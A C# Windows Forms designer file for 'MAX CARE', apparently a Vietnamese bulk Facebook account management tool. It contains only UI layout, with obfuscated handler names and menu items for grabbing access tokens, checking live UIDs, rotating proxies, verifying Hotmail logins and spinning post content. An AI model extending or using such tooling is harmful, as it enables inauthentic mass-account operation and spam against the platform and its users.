            this.getTokenEAAAAUToolStripMenuItem.Name = "getTokenEAAAAUToolStripMenuItem";
            this.getTokenEAAAAUToolStripMenuItem.Size = new System.Drawing.Size(253, 22);
            this.getTokenEAAAAUToolStripMenuItem.Text = "Get Token EAAAAU";
            this.getTokenEAAAAUToolStripMenuItem.Click += new System.EventHandler(this.A416A0A6);
            // 
            // getTokenEAAAAUBToolStripMenuItem
            // 
            this.getTokenEAAAAUBToolStripMenuItem.Name = "getTokenEAAAAUBToolStripMenuItem";
            this.getTokenEAAAAUBToolStripMenuItem.Size = new System.Drawing.Size(253, 22);
            this.getTokenEAAAAUBToolStripMenuItem.Text = "Get Token EAAAAU + Bật 2FA";
            this.getTokenEAAAAUBToolStripMenuItem.Click += new System.EventHandler(this.DB9D9112);
            // 
            // bunifuDragControl_0
            // 
            this.bunifuDragControl_0.Fixed = true;
            this.bunifuDragControl_0.Horizontal = true;
            this.bunifuDragControl_0.TargetControl = this.D7361528;
            this.bunifuDragControl_0.Vertical = true;
            // 
            // D7361528
            // 
            this.D7361528.Anchor = ((System.Windows.Forms.AnchorStyles)(((System.Windows.Forms.AnchorStyles.Top | System.Windows.Forms.AnchorStyles.Left) 
            | System.Windows.Forms.AnchorStyles.Right)));
            this.D7361528.BackColor = System.Drawing.Color.White;
            this.D7361528.Controls.Add(this.button1);
            this.D7361528.Controls.Add(this.picLanguage);
            this.D7361528.Controls.Add(this.pictureBox1);
            this.D7361528.Controls.Add(this.btnMinimize);
            this.D7361528.Controls.Add(this.btnMaximize);
            this.D7361528.Controls.Add(this.FD0D3133);
            this.D7361528.Controls.Add(this.bunifuCustomLabel1);
            this.D7361528.Cursor = System.Windows.Forms.Cursors.SizeAll;
            this.D7361528.Location = new System.Drawing.Point(0, 4);
            this.D7361528.Name = "D7361528";
            this.D7361528.Size = new System.Drawing.Size(1221, 29);
            this.D7361528.TabIndex = 0;
            this.D7361528.DoubleClick += new System.EventHandler(this.D7361528_DoubleClick);
            // 
            // picLanguage
            // 
            this.picLanguage.Anchor = ((System.Windows.Forms.AnchorStyles)((System.Windows.Forms.AnchorStyles.Top | System.Windows.Forms.AnchorStyles.Right)));
            this.picLanguage.Cursor = System.Windows.Forms.Cursors.Hand;
            this.picLanguage.Image = ((System.Drawing.Image)(resources.GetObject("picLanguage.Image")));
            this.picLanguage.Location = new System.Drawing.Point(1095, 2);
            this.picLanguage.Name = "picLanguage";
            this.picLanguage.Size = new System.Drawing.Size(25, 25);
            this.picLanguage.SizeMode = System.Windows.Forms.PictureBoxSizeMode.StretchImage;
            this.picLanguage.TabIndex = 13;
            this.picLanguage.TabStop = false;
            this.picLanguage.Click += new System.EventHandler(this.F909CB98);
            // 
            // pictureBox1
            // 
            this.pictureBox1.Cursor = System.Windows.Forms.Cursors.Arrow;
            this.pictureBox1.Image = ((System.Drawing.Image)(resources.GetObject("pictureBox1.Image")));
            this.pictureBox1.Location = new System.Drawing.Point(6, 1);
            this.pictureBox1.Name = "pictureBox1";
            this.pictureBox1.Size = new System.Drawing.Size(34, 27);
            this.pictureBox1.SizeMode = System.Windows.Forms.PictureBoxSizeMode.Zoom;
            this.pictureBox1.TabIndex = 12;
            this.pictureBox1.TabStop = false;
            this.pictureBox1.Click += new System.EventHandler(this.FCA97A32);
            this.pictureBox1.DoubleClick += new System.EventHandler(this.pictureBox1_DoubleClick);
            // 
            // btnMinimize
            // 
            this.btnMinimize.Cursor = System.Windows.Forms.Cursors.Hand;
            this.btnMinimize.Dock = System.Windows.Forms.DockStyle.Right;
            this.btnMinimize.FlatAppearance.BorderSize = 0;
            this.btnMinimize.FlatStyle = System.Windows.Forms.FlatStyle.Flat;
            this.btnMinimize.Font = new System.Drawing.Font("Microsoft Sans Serif", 11.25F, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.btnMinimize.ForeColor = System.Drawing.Color.White;
            this.btnMinimize.Image = ((System.Drawing.Image)(resources.GetObject("btnMinimize.Image")));
            this.btnMinimize.Location = new System.Drawing.Point(1125, 0);
            this.btnMinimize.Name = "btnMinimize";
            this.btnMinimize.Size = new System.Drawing.Size(32, 29);
            this.btnMinimize.TabIndex = 0;
            this.btnMinimize.TextImageRelation = System.Windows.Forms.TextImageRelation.ImageBeforeText;
            this.btnMinimize.UseVisualStyleBackColor = true;
            this.btnMinimize.Click += new System.EventHandler(this.btnMinimize_Click);
            // 
            // btnMaximize
            // 
            this.btnMaximize.Cursor = System.Windows.Forms.Cursors.Hand;
            this.btnMaximize.Dock = System.Windows.Forms.DockStyle.Right;
            this.btnMaximize.FlatAppearance.BorderSize = 0;
            this.btnMaximize.FlatStyle = System.Windows.Forms.FlatStyle.Flat;
            this.btnMaximize.Font = new System.Drawing.Font("Microsoft Sans Serif", 11.25F, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.btnMaximize.ForeColor = System.Drawing.Color.White;
            this.btnMaximize.Image = ((System.Drawing.Image)(resources.GetObject("btnMaximize.Image")));
            this.btnMaximize.Location = new System.Drawing.Point(1157, 0);
            this.btnMaximize.Name = "btnMaximize";
            this.btnMaximize.Size = new System.Drawing.Size(32, 29);
            this.btnMaximize.TabIndex = 1;
            this.btnMaximize.TextImageRelation = System.Windows.Forms.TextImageRelation.ImageBeforeText;
            this.btnMaximize.UseVisualStyleBackColor = true;
            this.btnMaximize.Click += new System.EventHandler(this.DCBFD33D);
            // 
            // FD0D3133
            // 
            this.FD0D3133.Cursor = System.Windows.Forms.Cursors.Hand;
            this.FD0D3133.Dock = System.Windows.Forms.DockStyle.Right;
            this.FD0D3133.FlatAppearance.BorderSize = 0;
            this.FD0D3133.FlatStyle = System.Windows.Forms.FlatStyle.Flat;
            this.FD0D3133.Font = new System.Drawing.Font("Microsoft Sans Serif", 11.25F, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.FD0D3133.ForeColor = System.Drawing.Color.White;
            this.FD0D3133.Image = ((System.Drawing.Image)(resources.GetObject("FD0D3133.Image")));
            this.FD0D3133.Location = new System.Drawing.Point(1189, 0);
            this.FD0D3133.Name = "FD0D3133";
            this.FD0D3133.Size = new System.Drawing.Size(32, 29);
            this.FD0D3133.TabIndex = 2;
            this.FD0D3133.TextImageRelation = System.Windows.Forms.TextImageRelation.ImageBeforeText;
            this.FD0D3133.UseVisualStyleBackColor = true;
            this.FD0D3133.Click += new System.EventHandler(this.B4196722);
            // 
            // bunifuCustomLabel1
            // 
            this.bunifuCustomLabel1.AutoSize = true;
            this.bunifuCustomLabel1.BackColor = System.Drawing.Color.Transparent;
            this.bunifuCustomLabel1.Cursor = System.Windows.Forms.Cursors.SizeAll;
            this.bunifuCustomLabel1.Font = new System.Drawing.Font("Tahoma", 9.75F, System.Drawing.FontStyle.Bold, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.bunifuCustomLabel1.ForeColor = System.Drawing.Color.Black;
            this.bunifuCustomLabel1.Location = new System.Drawing.Point(43, 6);
            this.bunifuCustomLabel1.Name = "bunifuCustomLabel1";
            this.bunifuCustomLabel1.Size = new System.Drawing.Size(607, 16);
            this.bunifuCustomLabel1.TabIndex = 3;
            this.bunifuCustomLabel1.Text = "MAX CARE v25.02.12 - Phần Mềm Quản Lý Và Chăm Sóc Tài Khoản Facebook - MIN SOFT" +
    "WARE";
            this.bunifuCustomLabel1.DoubleClick += new System.EventHandler(this.DD0FBA2B);
            // 
            // B509E091
            // 
            this.B509E091.Anchor = ((System.Windows.Forms.AnchorStyles)(((System.Windows.Forms.AnchorStyles.Top | System.Windows.Forms.AnchorStyles.Left) 
            | System.Windows.Forms.AnchorStyles.Right)));
            this.B509E091.AutoSize = false;
            this.B509E091.Dock = System.Windows.Forms.DockStyle.None;
            this.B509E091.Font = new System.Drawing.Font("Tahoma", 9.75F, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.B509E091.Items.AddRange(new System.Windows.Forms.ToolStripItem[] {
            this.toolStripMenuItem_0,
            this.toolStripMenuItem_1,
            this.AB3F03B7,
            this.FE1CD712,
            this.toolStripMenuItem_16,
            this.D9190FA0});
            this.B509E091.Location = new System.Drawing.Point(1, 37);
            this.B509E091.Name = "B509E091";
            this.B509E091.RenderMode = System.Windows.Forms.ToolStripRenderMode.Professional;
            this.B509E091.Size = new System.Drawing.Size(1221, 25);
            this.B509E091.Stretch = false;
            this.B509E091.TabIndex = 1;
            this.B509E091.Text = "menuStrip1";
            // 
            // toolStripMenuItem_0
            // 
            this.toolStripMenuItem_0.Image = ((System.Drawing.Image)(resources.GetObject("toolStripMenuItem_0.Image")));
            this.toolStripMenuItem_0.Name = "toolStripMenuItem_0";
            this.toolStripMenuItem_0.Size = new System.Drawing.Size(123, 21);
            this.toolStripMenuItem_0.Text = "Cấu hình chung";
            this.toolStripMenuItem_0.Click += new System.EventHandler(this.toolStripMenuItem_0_Click);
            // 
            // toolStripMenuItem_1
            // 
            this.toolStripMenuItem_1.Image = ((System.Drawing.Image)(resources.GetObject("toolStripMenuItem_1.Image")));
            this.toolStripMenuItem_1.Name = "toolStripMenuItem_1";
            this.toolStripMenuItem_1.Size = new System.Drawing.Size(143, 21);
            this.toolStripMenuItem_1.Text = "Cấu hình tương tác";
            this.toolStripMenuItem_1.TextDirection = System.Windows.Forms.ToolStripTextDirection.Horizontal;
            this.toolStripMenuItem_1.Click += new System.EventHandler(this.toolStripMenuItem_1_Click);
            // 
            // AB3F03B7
            // 
            this.AB3F03B7.Image = ((System.Drawing.Image)(resources.GetObject("AB3F03B7.Image")));
            this.AB3F03B7.Name = "AB3F03B7";
            this.AB3F03B7.Size = new System.Drawing.Size(131, 21);
            this.AB3F03B7.Text = "Cấu hình hiển thị";
            this.AB3F03B7.Click += new System.EventHandler(this.AB3F03B7_Click);
            // 
            // FE1CD712
            // 
            this.FE1CD712.Image = ((System.Drawing.Image)(resources.GetObject("FE1CD712.Image")));
            this.FE1CD712.Name = "FE1CD712";
            this.FE1CD712.Size = new System.Drawing.Size(133, 21);
            this.FE1CD712.Text = "Tài khoản đã xóa";
            this.FE1CD712.Click += new System.EventHandler(this.EA3FB09C);
            // 
            // toolStripMenuItem_16
            // 
            this.toolStripMenuItem_16.DropDownItems.AddRange(new System.Windows.Forms.ToolStripItem[] {
            this.findIdFacebookToolStripMenuItem,
            this.checkLiveUidToolStripMenuItem,
            this.checkProxyToolStripMenuItem1,
            this.B30CA8B2,
            this.B18E4084,
            this.toolStripMenuItem_17,
            this.checkStatusXproxyToolStripMenuItem,
            this.toolStripMenuItem2,
            this.toolStripMenuItem14,
            this.testSpinTextToolStripMenuItem,
            this.A4944B99,
            this.chatGPTToolStripMenuItem});
            this.toolStripMenuItem_16.Image = ((System.Drawing.Image)(resources.GetObject("toolStripMenuItem_16.Image")));
            this.toolStripMenuItem_16.Name = "toolStripMenuItem_16";
            this.toolStripMenuItem_16.Size = new System.Drawing.Size(80, 21);
            this.toolStripMenuItem_16.Text = "Tiện ích";
            // 
            // findIdFacebookToolStripMenuItem
            // 
            this.findIdFacebookToolStripMenuItem.Image = ((System.Drawing.Image)(resources.GetObject("findIdFacebookToolStripMenuItem.Image")));
            this.findIdFacebookToolStripMenuItem.Name = "findIdFacebookToolStripMenuItem";
            this.findIdFacebookToolStripMenuItem.Size = new System.Drawing.Size(240, 22);
            this.findIdFacebookToolStripMenuItem.Text = "Find Id Facebook";
            this.findIdFacebookToolStripMenuItem.Click += new System.EventHandler(this.findIdFacebookToolStripMenuItem_Click);
            // 
            // checkLiveUidToolStripMenuItem
            // 
            this.checkLiveUidToolStripMenuItem.Image = ((System.Drawing.Image)(resources.GetObject("checkLiveUidToolStripMenuItem.Image")));
            this.checkLiveUidToolStripMenuItem.Name = "checkLiveUidToolStripMenuItem";
            this.checkLiveUidToolStripMenuItem.Size = new System.Drawing.Size(240, 22);
            this.checkLiveUidToolStripMenuItem.Text = "Check Live Uid";
            this.checkLiveUidToolStripMenuItem.Click += new System.EventHandler(this.checkLiveUidToolStripMenuItem_Click);
            // 
            // checkProxyToolStripMenuItem1
            // 
            this.checkProxyToolStripMenuItem1.Image = ((System.Drawing.Image)(resources.GetObject("checkProxyToolStripMenuItem1.Image")));
            this.checkProxyToolStripMenuItem1.Name = "checkProxyToolStripMenuItem1";
            this.checkProxyToolStripMenuItem1.Size = new System.Drawing.Size(240, 22);
            this.checkProxyToolStripMenuItem1.Text = "Check Proxy";
            this.checkProxyToolStripMenuItem1.Click += new System.EventHandler(this.A404FE29);
            // 
            // B30CA8B2
            // 
            this.B30CA8B2.Image = ((System.Drawing.Image)(resources.GetObject("B30CA8B2.Image")));
            this.B30CA8B2.Name = "B30CA8B2";
            this.B30CA8B2.Size = new System.Drawing.Size(240, 22);
            this.B30CA8B2.Text = "Check Connect hotmail";
            this.B30CA8B2.Click += new System.EventHandler(this.FFAAD280);
            // 
            // B18E4084
            // 
            this.B18E4084.Image = ((System.Drawing.Image)(resources.GetObject("B18E4084.Image")));
            this.B18E4084.Name = "B18E4084";
            this.B18E4084.Size = new System.Drawing.Size(240, 22);
            this.B18E4084.Text = "Lọc trùng dữ liệu";
            this.B18E4084.Click += new System.EventHandler(this.AEA3EF30);
            // 
            // toolStripMenuItem_17
            // 
            this.toolStripMenuItem_17.Image = ((System.Drawing.Image)(resources.GetObject("toolStripMenuItem_17.Image")));
            this.toolStripMenuItem_17.Name = "toolStripMenuItem_17";
            this.toolStripMenuItem_17.Size = new System.Drawing.Size(240, 22);
            this.toolStripMenuItem_17.Text = "Xử lý chuỗi cơ bản";
            this.toolStripMenuItem_17.Click += new System.EventHandler(this.toolStripMenuItem_17_Click);
            // 
            // checkStatusXproxyToolStripMenuItem
            // 
            this.checkStatusXproxyToolStripMenuItem.Image = ((System.Drawing.Image)(resources.GetObject("checkStatusXproxyToolStripMenuItem.Image")));
            this.checkStatusXproxyToolStripMenuItem.Name = "checkStatusXproxyToolStripMenuItem";
            this.checkStatusXproxyToolStripMenuItem.Size = new System.Drawing.Size(240, 22);
            this.checkStatusXproxyToolStripMenuItem.Text = "Check status Xproxy/ProxyV6";
            this.checkStatusXproxyToolStripMenuItem.Click += new System.EventHandler(this.checkStatusXproxyToolStripMenuItem_Click);
            // 
            // toolStripMenuItem2
            // 
            this.toolStripMenuItem2.Image = ((System.Drawing.Image)(resources.GetObject("toolStripMenuItem2.Image")));
            this.toolStripMenuItem2.Name = "toolStripMenuItem2";
            this.toolStripMenuItem2.Size = new System.Drawing.Size(240, 22);
            this.toolStripMenuItem2.Text = "Check Tinsoft";
            this.toolStripMenuItem2.Click += new System.EventHandler(this.toolStripMenuItem2_Click);
            // 
            // toolStripMenuItem14
            // 
            this.toolStripMenuItem14.Image = ((System.Drawing.Image)(resources.GetObject("toolStripMenuItem14.Image")));
            this.toolStripMenuItem14.Name = "toolStripMenuItem14";
            this.toolStripMenuItem14.Size = new System.Drawing.Size(240, 22);
            this.toolStripMenuItem14.Text = "Hotmail";
            this.toolStripMenuItem14.Click += new System.EventHandler(this.toolStripMenuItem14_Click);
            // 
            // testSpinTextToolStripMenuItem
            // 
            this.testSpinTextToolStripMenuItem.Image = ((System.Drawing.Image)(resources.GetObject("testSpinTextToolStripMenuItem.Image")));
            this.testSpinTextToolStripMenuItem.Name = "testSpinTextToolStripMenuItem";
            this.testSpinTextToolStripMenuItem.Size = new System.Drawing.Size(240, 22);
            this.testSpinTextToolStripMenuItem.Text = "Test Spin Content";
            this.testSpinTextToolStripMenuItem.Click += new System.EventHandler(this.testSpinTextToolStripMenuItem_Click);
            // 
            // A4944B99
            // 
            this.A4944B99.Image = ((System.Drawing.Image)(resources.GetObject("A4944B99.Image")));
            this.A4944B99.Name = "A4944B99";
            this.A4944B99.Size = new System.Drawing.Size(240, 22);
            this.A4944B99.Text = "Hướng dẫn random icon";
            this.A4944B99.Click += new System.EventHandler(this.A4944B99_Click);
            // 
            // chatGPTToolStripMenuItem
            // 
            this.chatGPTToolStripMenuItem.Image = ((System.Drawing.Image)(resources.GetObject("chatGPTToolStripMenuItem.Image")));
            this.chatGPTToolStripMenuItem.Name = "chatGPTToolStripMenuItem";
            this.chatGPTToolStripMenuItem.Size = new System.Drawing.Size(240, 22);
            this.chatGPTToolStripMenuItem.Text = "ChatGPT";
            this.chatGPTToolStripMenuItem.Click += new System.EventHandler(this.chatGPTToolStripMenuItem_Click);
            // 
            // D9190FA0
            // 
            this.D9190FA0.Image = ((System.Drawing.Image)(resources.GetObject("D9190FA0.Image")));
            this.D9190FA0.Name = "D9190FA0";
            this.D9190FA0.Size = new System.Drawing.Size(76, 21);
            this.D9190FA0.Text = "Liên hệ";
            this.D9190FA0.Click += new System.EventHandler(this.D9190FA0_Click);
            // 
            // bunifuDragControl_1
            // 
            this.bunifuDragControl_1.Fixed = true;
            this.bunifuDragControl_1.Horizontal = true;
            this.bunifuDragControl_1.TargetControl = this.bunifuCustomLabel1;
            this.bunifuDragControl_1.Vertical = true;
            // 
            // toolTip_0
            // 
            this.toolTip_0.AutomaticDelay = 0;
            this.toolTip_0.AutoPopDelay = 30000;
            this.toolTip_0.InitialDelay = 0;
            this.toolTip_0.ReshowDelay = 40;
            // 
            // D4A7DE86
            // 
            this.D4A7DE86.Cursor = System.Windows.Forms.Cursors.Hand;
            this.D4A7DE86.FlatAppearance.BorderColor = System.Drawing.Color.Silver;
            this.D4A7DE86.FlatAppearance.CheckedBackColor = System.Drawing.Color.Silver;
            this.D4A7DE86.FlatStyle = System.Windows.Forms.FlatStyle.Flat;
            this.D4A7DE86.Font = new System.Drawing.Font("Tahoma", 8.25F, System.Drawing.FontStyle.Bold, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.D4A7DE86.Image = ((System.Drawing.Image)(resources.GetObject("D4A7DE86.Image")));
            this.D4A7DE86.ImageAlign = System.Drawing.ContentAlignment.MiddleRight;
            this.D4A7DE86.Location = new System.Drawing.Point(8, 71);
            this.D4A7DE86.Name = "D4A7DE86";
            this.D4A7DE86.Size = new System.Drawing.Size(133, 31);
            this.D4A7DE86.TabIndex = 2;
            this.D4A7DE86.Text = "Chạy Tương Tác";
            this.D4A7DE86.TextAlign = System.Drawing.ContentAlignment.MiddleLeft;
            this.toolTip_0.SetToolTip(this.D4A7DE86, "Bắt đầu chạy tương tác");
            this.D4A7DE86.UseVisualStyleBackColor = false;
            this.D4A7DE86.Click += new System.EventHandler(this.FA26AC17);
            // 
            // AddFileAccount
            // 
            this.AddFileAccount.BackgroundImage = ((System.Drawing.Image)(resources.GetObject("AddFileAccount.BackgroundImage")));
            this.AddFileAccount.BackgroundImageLayout = System.Windows.Forms.ImageLayout.None;
            this.AddFileAccount.Cursor = System.Windows.Forms.Cursors.Hand;
            this.AddFileAccount.FlatAppearance.BorderColor = System.Drawing.Color.Silver;
            this.AddFileAccount.FlatStyle = System.Windows.Forms.FlatStyle.Flat;
            this.AddFileAccount.Location = new System.Drawing.Point(395, 2);
            this.AddFileAccount.Name = "AddFileAccount";
            this.AddFileAccount.Size = new System.Drawing.Size(25, 25);
            this.AddFileAccount.TabIndex = 4;
            this.toolTip_0.SetToolTip(this.AddFileAccount, "Thêm thư mục");
            this.AddFileAccount.Click += new System.EventHandler(this.CD02ABB7);
            // 
            // btnDeleteFile
            // 
            this.btnDeleteFile.BackColor = System.Drawing.Color.White;
            this.btnDeleteFile.BackgroundImage = ((System.Drawing.Image)(resources.GetObject("btnDeleteFile.BackgroundImage")));
            this.btnDeleteFile.BackgroundImageLayout = System.Windows.Forms.ImageLayout.None;
            this.btnDeleteFile.Cursor = System.Windows.Forms.Cursors.Hand;
            this.btnDeleteFile.FlatAppearance.BorderColor = System.Drawing.Color.Silver;
            this.btnDeleteFile.FlatStyle = System.Windows.Forms.FlatStyle.Flat;
            this.btnDeleteFile.Location = new System.Drawing.Point(457, 2);
            this.btnDeleteFile.Name = "btnDeleteFile";
            this.btnDeleteFile.Size = new System.Drawing.Size(25, 25);
            this.btnDeleteFile.TabIndex = 5;
            this.toolTip_0.SetToolTip(this.btnDeleteFile, "Xóa thư mục");
            this.btnDeleteFile.UseVisualStyleBackColor = false;
            this.btnDeleteFile.Click += new System.EventHandler(this.btnDeleteFile_Click);
            // 
            // FB165181
            // 
            this.FB165181.BackColor = System.Drawing.Color.White;
            this.FB165181.BackgroundImage = ((System.Drawing.Image)(resources.GetObject("FB165181.BackgroundImage")));
            this.FB165181.BackgroundImageLayout = System.Windows.Forms.ImageLayout.None;
            this.FB165181.Cursor = System.Windows.Forms.Cursors.Hand;
            this.FB165181.FlatAppearance.BorderColor = System.Drawing.Color.Silver;
            this.FB165181.FlatStyle = System.Windows.Forms.FlatStyle.Flat;
            this.FB165181.Location = new System.Drawing.Point(426, 2);
            this.FB165181.Name = "FB165181";
            this.FB165181.Size = new System.Drawing.Size(25, 25);
            this.FB165181.TabIndex = 5;
            this.toolTip_0.SetToolTip(this.FB165181, "Sửa tên thư mục");
            this.FB165181.UseVisualStyleBackColor = false;
            this.FB165181.Click += new System.EventHandler(this.FB165181_Click);
            // 
            // btnLoadAcc
            // 
            this.btnLoadAcc.BackgroundImage = ((System.Drawing.Image)(resources.GetObject("btnLoadAcc.BackgroundImage")));
            this.btnLoadAcc.BackgroundImageLayout = System.Windows.Forms.ImageLayout.Center;
            this.btnLoadAcc.Cursor = System.Windows.Forms.Cursors.Hand;
            this.btnLoadAcc.FlatAppearance.BorderColor = System.Drawing.Color.Silver;
            this.btnLoadAcc.FlatStyle = System.Windows.Forms.FlatStyle.Flat;
            this.btnLoadAcc.Location = new System.Drawing.Point(489, 2);
            this.btnLoadAcc.Name = "btnLoadAcc";
            this.btnLoadAcc.Size = new System.Drawing.Size(25, 25);
            this.btnLoadAcc.TabIndex = 6;
            this.toolTip_0.SetToolTip(this.btnLoadAcc, "Load lại danh sách");
            this.btnLoadAcc.Click += new System.EventHandler(this.btnLoadAcc_Click);
            // 
            // DA036314
            // 
            this.DA036314.Anchor = ((System.Windows.Forms.AnchorStyles)((System.Windows.Forms.AnchorStyles.Top | System.Windows.Forms.AnchorStyles.Right)));
            this.DA036314.BackColor = System.Drawing.Color.Gainsboro;
            this.DA036314.Controls.Add(this.lblTrangThai);
            this.DA036314.Location = new System.Drawing.Point(848, 36);
            this.DA036314.Name = "DA036314";
            this.DA036314.Size = new System.Drawing.Size(373, 26);
            this.DA036314.TabIndex = 10;
            this.DA036314.Visible = false;
            // 
            // lblTrangThai
            // 
            this.lblTrangThai.Dock = System.Windows.Forms.DockStyle.Fill;
            this.lblTrangThai.Font = new System.Drawing.Font("Tahoma", 9.75F, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.lblTrangThai.Location = new System.Drawing.Point(0, 0);
            this.lblTrangThai.Name = "lblTrangThai";
            this.lblTrangThai.Size = new System.Drawing.Size(373, 26);
            this.lblTrangThai.TabIndex = 0;
            this.lblTrangThai.TextAlign = System.Drawing.ContentAlignment.MiddleRight;
            // 
            // miniToolStrip
            // 
            this.miniToolStrip.AccessibleName = "New item selection";
            this.miniToolStrip.AccessibleRole = System.Windows.Forms.AccessibleRole.ButtonDropDown;
            this.miniToolStrip.AutoSize = false;
            this.miniToolStrip.BackColor = System.Drawing.SystemColors.Control;
            this.miniToolStrip.Dock = System.Windows.Forms.DockStyle.None;
            this.miniToolStrip.Font = new System.Drawing.Font("Tahoma", 9.75F, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.miniToolStrip.Location = new System.Drawing.Point(0, 0);
            this.miniToolStrip.Name = "miniToolStrip";
            this.miniToolStrip.Size = new System.Drawing.Size(1222, 22);
            this.miniToolStrip.SizingGrip = false;
            this.miniToolStrip.TabIndex = 9;
            // 
            // toolStripStatusLabel1
            // 
            this.toolStripStatusLabel1.Font = new System.Drawing.Font("Tahoma", 9.75F, System.Drawing.FontStyle.Bold, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.toolStripStatusLabel1.Name = "toolStripStatusLabel1";
            this.toolStripStatusLabel1.Size = new System.Drawing.Size(78, 17);
            this.toolStripStatusLabel1.Text = "Trạng thái:";
            // 
            // D2ABB600
            // 
            this.D2ABB600.Font = new System.Drawing.Font("Tahoma", 8.25F, System.Drawing.FontStyle.Bold, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.D2ABB600.ForeColor = System.Drawing.Color.Green;
            this.D2ABB600.Name = "D2ABB600";
            this.D2ABB600.Size = new System.Drawing.Size(97, 17);
            this.D2ABB600.Text = "Đang kiểm tra...";
            // 
            // A787E619
            // 
            this.A787E619.Font = new System.Drawing.Font("Tahoma", 9.75F, System.Drawing.FontStyle.Bold, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.A787E619.Name = "A787E619";
            this.A787E619.Size = new System.Drawing.Size(81, 17);
            this.A787E619.Text = "Mã thiết bị:";
            // 
            // lblKey
            // 
            this.lblKey.Font = new System.Drawing.Font("Tahoma", 8.25F, System.Drawing.FontStyle.Bold, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.lblKey.ForeColor = System.Drawing.Color.Teal;
            this.lblKey.Name = "lblKey";
            this.lblKey.Size = new System.Drawing.Size(49, 17);
            this.lblKey.Text = "******";
            // 
            // toolStripStatusLabel8
            // 
            this.toolStripStatusLabel8.Font = new System.Drawing.Font("Tahoma", 9.75F, System.Drawing.FontStyle.Bold, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.toolStripStatusLabel8.Name = "toolStripStatusLabel8";
            this.toolStripStatusLabel8.Size = new System.Drawing.Size(41, 17);
            this.toolStripStatusLabel8.Text = "User:";
            // 
            // txbUid
            // 
            this.txbUid.Name = "txbUid";
            this.txbUid.Size = new System.Drawing.Size(0, 17);
            // 
            // lblUser
            // 
            this.lblUser.Name = "lblUser";
            this.lblUser.Size = new System.Drawing.Size(55, 17);
            this.lblUser.Text = "******";
            // 
            // D51CD119
            // 
            this.D51CD119.Font = new System.Drawing.Font("Tahoma", 8.25F, System.Drawing.FontStyle.Bold, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.D51CD119.IsLink = true;
            this.D51CD119.Name = "D51CD119";
            this.D51CD119.Size = new System.Drawing.Size(66, 17);
            this.D51CD119.Text = "Đăng xuất";
            this.D51CD119.Click += new System.EventHandler(this.D51CD119_Click);
            // 
            // AE18C730
            // 
            this.AE18C730.Font = new System.Drawing.Font("Tahoma", 9.75F, System.Drawing.FontStyle.Bold, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.AE18C730.Name = "AE18C730";
            this.AE18C730.Size = new System.Drawing.Size(98, 17);
            this.AE18C730.Text = "Ngày hết hạn:";
            // 
            // lblDateExpried
            // 
            this.lblDateExpried.Name = "lblDateExpried";
            this.lblDateExpried.Size = new System.Drawing.Size(73, 17);
            this.lblDateExpried.Text = "20/10/2020";
            // 
            // toolStripStatusLabel4
            // 
            this.toolStripStatusLabel4.Font = new System.Drawing.Font("Tahoma", 9.75F, System.Drawing.FontStyle.Bold, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.toolStripStatusLabel4.Name = "toolStripStatusLabel4";
            this.toolStripStatusLabel4.Size = new System.Drawing.Size(59, 17);
            this.toolStripStatusLabel4.Text = "Bôi đen:";
            // 
            // lblCountHighline
            // 
            this.lblCountHighline.Font = new System.Drawing.Font("Tahoma", 9.75F, System.Drawing.FontStyle.Bold, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.lblCountHighline.ForeColor = System.Drawing.Color.Blue;
            this.lblCountHighline.Name = "lblCountHighline";
            this.lblCountHighline.Size = new System.Drawing.Size(15, 17);
            this.lblCountHighline.Text = "0";
            // 
            // toolStripStatusLabel5
            // 
            this.toolStripStatusLabel5.Font = new System.Drawing.Font("Tahoma", 9.75F, System.Drawing.FontStyle.Bold, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.toolStripStatusLabel5.Name = "toolStripStatusLabel5";
            this.toolStripStatusLabel5.Size = new System.Drawing.Size(65, 17);
            this.toolStripStatusLabel5.Text = "Đã chọn:";
            // 
            // lblCountSelect
            // 
            this.lblCountSelect.Font = new System.Drawing.Font("Tahoma", 9.75F, System.Drawing.FontStyle.Bold, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.lblCountSelect.ForeColor = System.Drawing.Color.FromArgb(((int)(((byte)(0)))), ((int)(((byte)(64)))), ((int)(((byte)(0)))));
            this.lblCountSelect.Name = "lblCountSelect";
            this.lblCountSelect.Size = new System.Drawing.Size(15, 17);
            this.lblCountSelect.Text = "0";
            // 
            // toolStripStatusLabel7
            // 
            this.toolStripStatusLabel7.Font = new System.Drawing.Font("Tahoma", 9.75F, System.Drawing.FontStyle.Bold, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.toolStripStatusLabel7.Name = "toolStripStatusLabel7";
            this.toolStripStatusLabel7.Size = new System.Drawing.Size(52, 17);
            this.toolStripStatusLabel7.Text = "Tất cả:";
            // 
            // lblCountTotal
            // 
            this.lblCountTotal.Font = new System.Drawing.Font("Tahoma", 9.75F, System.Drawing.FontStyle.Bold, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.lblCountTotal.ForeColor = System.Drawing.Color.Maroon;
            this.lblCountTotal.Name = "lblCountTotal";
            this.lblCountTotal.Size = new System.Drawing.Size(15, 17);
            this.lblCountTotal.Text = "0";
            // 
            // B50434B6
            // 
            this.B50434B6.Font = new System.Drawing.Font("Tahoma", 9.75F, System.Drawing.FontStyle.Bold, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.B50434B6.Name = "B50434B6";
